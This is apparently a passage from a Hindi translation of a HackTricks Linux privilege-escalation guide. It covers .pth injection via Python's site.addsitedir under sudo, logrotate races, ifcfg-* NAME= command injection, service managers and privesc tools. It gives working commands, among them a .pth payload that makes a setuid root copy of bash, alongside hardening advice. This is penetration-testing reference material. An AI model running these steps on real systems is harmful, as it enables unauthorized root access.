जब sudo-अनुमत या अन्यथा विशेषाधिकार प्राप्त Python प्रोग्राम, मौजूदा उपयोगकर्ता या उसके किसी समूह द्वारा लिखने योग्य डायरेक्टरी पर `site.addsitedir()` कॉल करता है, तो इससे विशेषाधिकार बढ़ाने का रास्ता बन जाता है। विशेषाधिकार प्राप्त प्रोग्राम अपना सामान्य कार्य शुरू करने से पहले, अपना इम्पोर्ट पाथ सेट करते समय `.pth` कोड चलाता है।<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

चलाए जा सकने वाले `.pth` कंटेंट को एक ही पंक्ति में होना चाहिए, लेकिन सेमीकोलन से कई स्टेटमेंट लिखे जा सकते हैं। उदाहरण के लिए, रूट के रूप में चलने वाला पाथ Bash की setuid कॉपी बना सकता है; Bash को `-p` के साथ चलाएँ, ताकि वह अपनी प्रभावी ID बनाए रखे।<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

`-S` विकल्प केवल Python के स्वचालित `site` इनिशियलाइज़ेशन को बंद करता है। यह उस प्रोग्राम से सुरक्षा नहीं देता जो स्पष्ट रूप से `site` इम्पोर्ट करता है और `site.addsitedir()` कॉल करता है। विशेषाधिकार प्राप्त इम्पोर्ट पाथ से हमलावर के लिखने योग्य डायरेक्टरियाँ हटाएँ और सुनिश्चित करें कि डायरेक्टरी तथा उसकी `.pth` फ़ाइलें केवल विशेषाधिकार प्राप्त व्यवस्थापक के स्वामित्व में हों और वही उनमें लिख सके।<sup>[[38]](#references)[[39]](#references)</sup>

### <span class="translation-source-anchor" id="logrotate-exploitation"></span>Logrotate का दुरुपयोग

विशेषाधिकार प्राप्त `logrotate` जॉब, किसी कम विशेषाधिकार वाले उपयोगकर्ता द्वारा रोटेशन के दौरान बदली या रीडायरेक्ट की जा सकने वाली डायरेक्टरी के भीतर लॉग को वास्तव में रोटेट करते समय, अलग-अलग उपयोगकर्ताओं के बीच फ़ाइल लिखने का रास्ता बना सकती है। केवल लिखने योग्य लॉग मिलना शुरुआती संकेत है। सटीक सक्रिय नियम और उसके `create`, `olddir` तथा `su` निर्देशों की पुष्टि करें; शेड्यूलर की प्रभावी पहचान; लॉग की पैरेंट डायरेक्टरी पर लिखने और खोजने के अधिकार; और यह कि इंस्टॉल किया गया बिल्ड तथा नीति गंतव्य बदलने की अनुमति देते हैं या नहीं। स्टार्टअप फ़ाइल में लिखे गए कंटेंट से कमांड चलाने के लिए, बाद में विशेषाधिकार प्राप्त शेल को उस फ़ाइल को लोड भी करना होगा। रोटेशन शुरू किए या रेस आज़माए बिना शेड्यूल, नियम, संस्करण/पैकेजिंग और पाथ का मेटाडेटा जाँचें।

> [!TIP]
> केवल `3.18.0` या किसी भी संस्करण स्ट्रिंग को शोषण-क्षमता की सीमा न मानें। [अपस्ट्रीम के बदलावों का लॉग](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md) कई रिलीज़ में डायरेक्टरी और सिमलिंक को अधिक सुरक्षित बनाने वाले बदलाव दर्ज करता है, और वितरणों में ये सुधार पहले से शामिल किए जा सकते हैं। [अपस्ट्रीम मैनुअल](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in) की सलाह है कि जब रूट, गैर-विशेषाधिकार प्राप्त उपयोगकर्ताओं के नियंत्रण वाली डायरेक्टरियों में लॉग रोटेट करे, तो `su` का उपयोग करें; प्रभावी नियम और वास्तविक व्यवहार की पुष्टि करें।

कमज़ोरी के बारे में अधिक विस्तृत जानकारी इस पृष्ठ पर मिल सकती है: [https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition)।<sup>[[37]](#references)</sup>

आप [**logrotten**](https://github.com/whotwagner/logrotten) से इस कमज़ोरी का फायदा उठा सकते हैं।

यह कमज़ोरी [**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **(nginx लॉग)** के बहुत समान है, इसलिए जब भी आपको पता चले कि आप लॉग बदल सकते हैं, तो जाँचें कि उन लॉग का प्रबंधन कौन कर रहा है और क्या आप लॉग को सिम्लिंक से बदलकर विशेषाधिकार बढ़ा सकते हैं।

### <span class="translation-source-anchor" id="etcsysconfignetwork-scripts-centosredhat"></span>/etc/sysconfig/network-scripts/ (सेंटओएस/रेड हैट)

**कमज़ोरी का संदर्भ:** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f)।<sup>[[20]](#references)</sup>

`ifcfg-*` फ़ाइल आगे की जाँच का संकेत है, जब कम विशेषाधिकार वाला उपयोगकर्ता इसे बना या बदल सकता हो **और** विशेषाधिकार प्राप्त नेटवर्क-सक्रियण प्रक्रिया ठीक उसी फ़ाइल को पढ़ती हो। प्रभावी फ़ाइल और निर्देशिका अनुमतियों, चुने गए इंटरफ़ेस, स्थापित `ifup`/`ifdown` कार्यान्वयन और उसे चलाने वाले की पुष्टि करें। केवल लिखने योग्य फ़ाइल से कोड निष्पादित नहीं होता। [Red Hat की RHEL 7 नेटवर्किंग गाइड](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files) पुराने नेटवर्क स्क्रिप्ट और NetworkManager में अंतर बताती है: बाद वाला अपने आप पहले वाले को सक्रिय नहीं करता। [RHEL 8 के दस्तावेज़ बताते हैं](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking) कि उसका डिफ़ॉल्ट `ifup`/`ifdown` NetworkManager का उपयोग करता है, जबकि वैकल्पिक पुराना पैकेज शेल स्क्रिप्ट उपलब्ध कराता है।

ऐसे सिस्टम पर जो वास्तव में विशेषाधिकार प्राप्त पुरानी स्क्रिप्ट का उपयोग करता है, बिना उद्धरण वाला, शेल द्वारा स्रोत के रूप में पढ़ा गया `ifcfg-*` असाइनमेंट, जैसे `NAME=`, कोड निष्पादन की सीमा पार कर सकता है। सटीक पार्सर, मान और सक्रियण प्रक्रिया की पुष्टि करें; फ़ाइल नाम या NetworkManager की मौजूदगी से शेल द्वारा व्याख्या का अनुमान न लगाएँ। ऐसा sudo-अनुमति-प्राप्त रैपर जो कॉलर का इनपुट `ifcfg-*` फ़ाइल में लिखता है और फिर पुराने `ifup` को कॉल करता है, इस सीमा तक पहुँचने का एक अलग रास्ता है, भले ही कॉलर सीधे फ़ाइल संपादित न कर सके।

उदाहरण के लिए: _/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
NAME=Network /bin/id
ONBOOT=yes
DEVICE=eth0
```

(_Network और /bin/id के बीच की खाली जगह पर ध्यान दें_)

### <span class="translation-source-anchor" id="init-initd-systemd-and-rcd"></span>**init, init.d, systemd और rc.d**

`/etc/init.d` निर्देशिका System V init (SysVinit) के लिए **स्क्रिप्ट** रखती है, जो **क्लासिक Linux सेवा प्रबंधन प्रणाली** है। इसमें सेवाओं को `start`, `stop`, `restart` और कभी-कभी `reload` करने वाली स्क्रिप्ट शामिल हैं। इन्हें सीधे या `/etc/rc?.d/` में मौजूद प्रतीकात्मक लिंक के ज़रिए चलाया जा सकता है। Redhat सिस्टम में एक वैकल्पिक पथ `/etc/rc.d/init.d` है।

दूसरी ओर, `/etc/init` का संबंध **Upstart** से है, जो Ubuntu द्वारा शुरू की गई एक नई **सेवा प्रबंधन प्रणाली** है और सेवा प्रबंधन कार्यों के लिए कॉन्फ़िगरेशन फ़ाइलों का उपयोग करती है। Upstart पर संक्रमण के बावजूद, Upstart की संगतता परत के कारण SysVinit स्क्रिप्ट का उपयोग Upstart कॉन्फ़िगरेशन के साथ-साथ अब भी किया जाता है।

**systemd** एक आधुनिक आरंभीकरण और सेवा प्रबंधक के रूप में उभरा है, जो माँग पर डेमन शुरू करने, ऑटोमाउंट प्रबंधन और सिस्टम स्थिति के स्नैपशॉट जैसी उन्नत सुविधाएँ देता है। यह वितरण पैकेजों के लिए फ़ाइलों को `/usr/lib/systemd/` में और प्रशासक द्वारा किए गए बदलावों के लिए `/etc/systemd/system/` में व्यवस्थित करता है, जिससे सिस्टम प्रशासन की प्रक्रिया सरल होती है।<sup>[[21]](#references)</sup>

## <span class="translation-source-anchor" id="other-tricks"></span>अन्य तरकीबें

### <span class="translation-source-anchor" id="nfs-privilege-escalation"></span>NFS विशेषाधिकार वृद्धि


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### <span class="translation-source-anchor" id="escaping-from-restricted-shells"></span>प्रतिबंधित शेल से बाहर निकलना


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### <span class="translation-source-anchor" id="cisco---vmanage"></span>सिस्को - vmanage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="android-rooting-frameworks-manager-channel-abuse"></span>Android रूटिंग फ़्रेमवर्क: मैनेजर-चैनल का दुरुपयोग

Android रूटिंग फ़्रेमवर्क आमतौर पर उपयोगकर्ता स्पेस मैनेजर को विशेषाधिकार-युक्त कर्नेल कार्यक्षमता उपलब्ध कराने के लिए syscall को हुक करते हैं। कमज़ोर मैनेजर प्रमाणीकरण (जैसे, FD-क्रम पर आधारित सिग्नेचर जाँच या कमज़ोर पासवर्ड योजनाएँ) किसी स्थानीय ऐप को मैनेजर का रूप धरने और पहले से रूट किए गए डिवाइस पर root तक विशेषाधिकार बढ़ाने में सक्षम बना सकता है। अधिक जानकारी और शोषण का विवरण यहाँ देखें:


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## <span class="translation-source-anchor" id="vmware-tools-service-discovery-lpe-cwe-426-via-regex-based-exec-cve-2025-41244"></span>रेगेक्स-आधारित exec के ज़रिए VMware Tools सेवा खोज LPE (CWE-426) (CVE-2025-41244)

VMware Tools/Aria Operations में रेगेक्स-आधारित सेवा खोज, प्रक्रिया कमांड लाइन से बाइनरी पथ निकाल सकती है और उसे विशेषाधिकार-युक्त संदर्भ में -v के साथ चला सकती है। अत्यधिक उदार पैटर्न (जैसे, \S का उपयोग) लिखने योग्य स्थानों (जैसे, /tmp/httpd) में हमलावर द्वारा रखे गए listener से मेल खा सकते हैं, जिससे root के रूप में निष्पादन हो सकता है (CWE-426 अविश्वसनीय खोज पथ)।<sup>[[27]](#references)</sup>

अधिक जानकारी और अन्य खोज/निगरानी स्टैक पर लागू होने वाला सामान्यीकृत पैटर्न यहाँ देखें:

{{#ref}}
../../main-system-information/kernel-lpe-cves/vmware-tools-service-discovery-untrusted-search-path-cve-2025-41244.md
{{#endref}}

## <span class="translation-source-anchor" id="kernel-security-protections"></span>कर्नेल सुरक्षा सुरक्षा उपाय

- [https://github.com/a13xp0p0v/kconfig-hardened-check](https://github.com/a13xp0p0v/kconfig-hardened-check)
- [https://github.com/a13xp0p0v/linux-kernel-defence-map](https://github.com/a13xp0p0v/linux-kernel-defence-map)

## <span class="translation-source-anchor" id="more-help"></span>और सहायता

[स्थिर impacket बाइनरी](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="linuxunix-privesc-tools"></span>Linux/Unix प्रिविलेज एस्केलेशन टूल्स

### <span class="translation-source-anchor" id="best-tool-to-look-for-linux-local-privilege-escalation-vectors-linpeas"></span>**Linux में स्थानीय विशेषाधिकार वृद्धि के रास्ते खोजने के लिए सबसे अच्छा टूल:** [**LinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)

**LinEnum**: [https://github.com/rebootuser/LinEnum](https://github.com/rebootuser/LinEnum)(-t विकल्प)\
**एन्यूमी**: [https://github.com/luke-goddard/enumy](https://github.com/luke-goddard/enumy)\
**यूनिक्स विशेषाधिकार वृद्धि जाँच:** [http://pentestmonkey.net/tools/audit/unix-privesc-check](http://pentestmonkey.net/tools/audit/unix-privesc-check)\
**लिनक्स प्रिविलेज चेकर:** [www.securitysift.com/download/linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py)\
**BeeRoot:** [https://github.com/AlessandroZ/BeRoot/tree/master/Linux](https://github.com/AlessandroZ/BeRoot/tree/master/Linux)\
**Kernelpop:** Linux और MAC में कर्नेल की कमजोरियों की सूची बनाएँ [https://github.com/spencerdodd/kernelpop](https://github.com/spencerdodd/kernelpop)\
**मेटास्प्लॉइट:** _**multi/recon/local_exploit_suggester**_\
**लिनक्स एक्सप्लॉइट सुझावक:** [https://github.com/mzet-/linux-exploit-suggester](https://github.com/mzet-/linux-exploit-suggester)\
**EvilAbigail (भौतिक पहुँच):** [https://github.com/GDSSecurity/EvilAbigail](https://github.com/GDSSecurity/EvilAbigail)\
**और स्क्रिप्टों का संकलन**: [https://github.com/1N3/PrivEsc](https://github.com/1N3/PrivEsc)



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [0xdf – HTB Planning (क्रॉनटैब UI प्रिविलेज एस्केलेशन, zip -P क्रेडेंशियल का पुनः उपयोग)](https://0xdf.gitlab.io/2025/09/13/htb-planning.html)
- [2] [0xdf – HTB Era: क्रॉन द्वारा चलाए जाने वाले मॉनिटर के लिए जाली .text_sig पेलोड](https://0xdf.gitlab.io/2025/11/29/htb-era.html)
- [3] [0xdf – Holiday Hack Challenge 2025: Neighborhood Watch बायपास (sudo env_keep PATH हाइजैक)](https://0xdf.gitlab.io/holidayhack2025/act1/neighborhood-watch)
- [4] [alseambusher/crontab-ui](https://github.com/alseambusher/crontab-ui)
- [5] [Linux प्रिविलेज एस्केलेशन की मूल बातें](https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/)
- [6] [Linux प्रिविलेज एस्केलेशन गाइड](https://payatu.com/guide-linux-privilege-escalation/)
- [7] [हमला और बचाव: 2016 की Linux प्रिविलेज एस्केलेशन तकनीकें](https://pen-testing.sans.org/resources/papers/gcih/attack-defend-linux-privilege-escalation-techniques-2016-152744)
- [8] [कमांड एक्ज़ीक्यूशन की किसी को उम्मीद नहीं होती!](http://0x90909090.blogspot.com/2015/07/no-one-expect-command-execution.html)
- [9] [Sudo (LD_PRELOAD) (Linux प्रिविलेज एस्केलेशन)](https://touhidshaikh.com/blog/?p=827)
- [10] [lpeworkshop – लैब अभ्यासों की चरण-दर-चरण जानकारी - Linux.pdf](https://github.com/sagishahar/lpeworkshop/blob/master/Lab%20Exercises%20Walkthrough%20-%20Linux.pdf)
- [11] [frizb/Linux-Privilege-Escalation: Linux प्रिविलेज एस्केलेशन के लिए सुझाव और तरकीबें](https://github.com/frizb/Linux-Privilege-Escalation)
- [12] [lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits)
- [13] [rtcrowley/linux-private-i: Linux एन्यूमरेशन और प्रिविलेज एस्केलेशन टूल](https://github.com/rtcrowley/linux-private-i)
- [14] [सॉकेट क्या है?](https://www.linux.com/news/what-socket/)
- [15] [Peppo (Proving Grounds) की समाधान-रिपोर्ट](https://muzec0318.github.io/posts/PG/peppo.html)
- [16] [D-BUS से जुड़ें](https://www.linuxjournal.com/article/7744)
- [17] [SUID एक्ज़ीक्यूटेबल्स द्वारा Linux प्रिविलेज एस्केलेशन](https://blog.certcube.com/suid-executables-linux-privilege-escalation/)
- [18] [Sudo भाग-2 – Linux प्रिविलेज एस्केलेशन](https://juggernaut-sec.com/sudo-part-2-lpe)
- [19] [Linux पर ACL कैसे प्रबंधित करें](https://linuxconfig.org/how-to-manage-acls-on-linux)
- [20] [network-scripts के ज़रिए Redhat/CentOS में root एक्सेस](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f)
- [21] [systemd क्या है?](https://www.linode.com/docs/guides/what-is-systemd/)
- [22] [0xdf – HTB Eureka (लॉग के ज़रिए बैश अंकगणितीय इंजेक्शन, संपूर्ण शोषण-श्रृंखला)](https://0xdf.gitlab.io/2025/08/30/htb-eureka.html)
- [23] [GNU Bash मैनुअल – BASH_ENV (गैर-इंटरैक्टिव स्टार्टअप फ़ाइल)](https://www.gnu.org/software/bash/manual/bash.html#index-BASH_005fENV)
- [24] [0xdf – HTB परिवेश (sudo env_keep BASH_ENV → रूट)](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)
- [25] [0xdf – HTB Previous (sudo terraform dev_overrides + TF_VAR सिमलिंक प्रिविलेज एस्केलेशन)](https://0xdf.gitlab.io/2026/01/10/htb-previous.html)
- [26] [0xdf – HTB Slonik (pg_basebackup क्रॉन कॉपी → SUID bash)](https://0xdf.gitlab.io/2026/02/12/htb-slonik.html)
- [27] [NVISO – आप नाम बताइए, VMware उसे एस्केलेट कर देता है (CVE-2025-41244)](https://blog.nviso.eu/2025/09/29/you-name-it-vmware-elevates-it-cve-2025-41244/)
- [28] [Stratascale – CVE-2025-32463: Sudo Chroot विशेषाधिकार एस्केलेशन](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/)
- [29] [Rich Mirch – CVE-2025-32462 और CVE-2025-32463 Sudo विशेषाधिकार-एस्केलेशन कमजोरियाँ](https://blog.mirch.io/sudo-elevation-of-privilege-vulnerabilities/)
- [30] [0xdf – HTB: ब्राउज़ किया गया](https://0xdf.gitlab.io/2026/03/28/htb-browsed.html)
- [31] [PEP 3147 – PYC रिपॉज़िटरी डायरेक्टरी](https://peps.python.org/pep-3147/)
- [32] [Python importlib दस्तावेज़](https://docs.python.org/3/library/importlib.html)
- [33] [polkit/polkit समस्या #74](https://gitlab.freedesktop.org/polkit/polkit/issues/74)
- [34] [mirchr/security-research](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh)
- [35] [@paragonsec का ट्वीट](https://twitter.com/paragonsec/status/1071152249529884674)
- [36] [redsiege.com - Linux पर पासवर्ड लॉग करना](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux)
- [37] [tech.feedyourhead.at - Logrotate रेस कंडीशन का विवरण](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition)
- [38] [Python 3.10 दस्तावेज़ – `site` और पाथ कॉन्फ़िगरेशन फ़ाइलें](https://docs.python.org/3.10/library/site.html)
- [39] [0xdf – HTB: स्मार्टहायर](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
{{#include ../../../banners/hacktricks-training.md}}
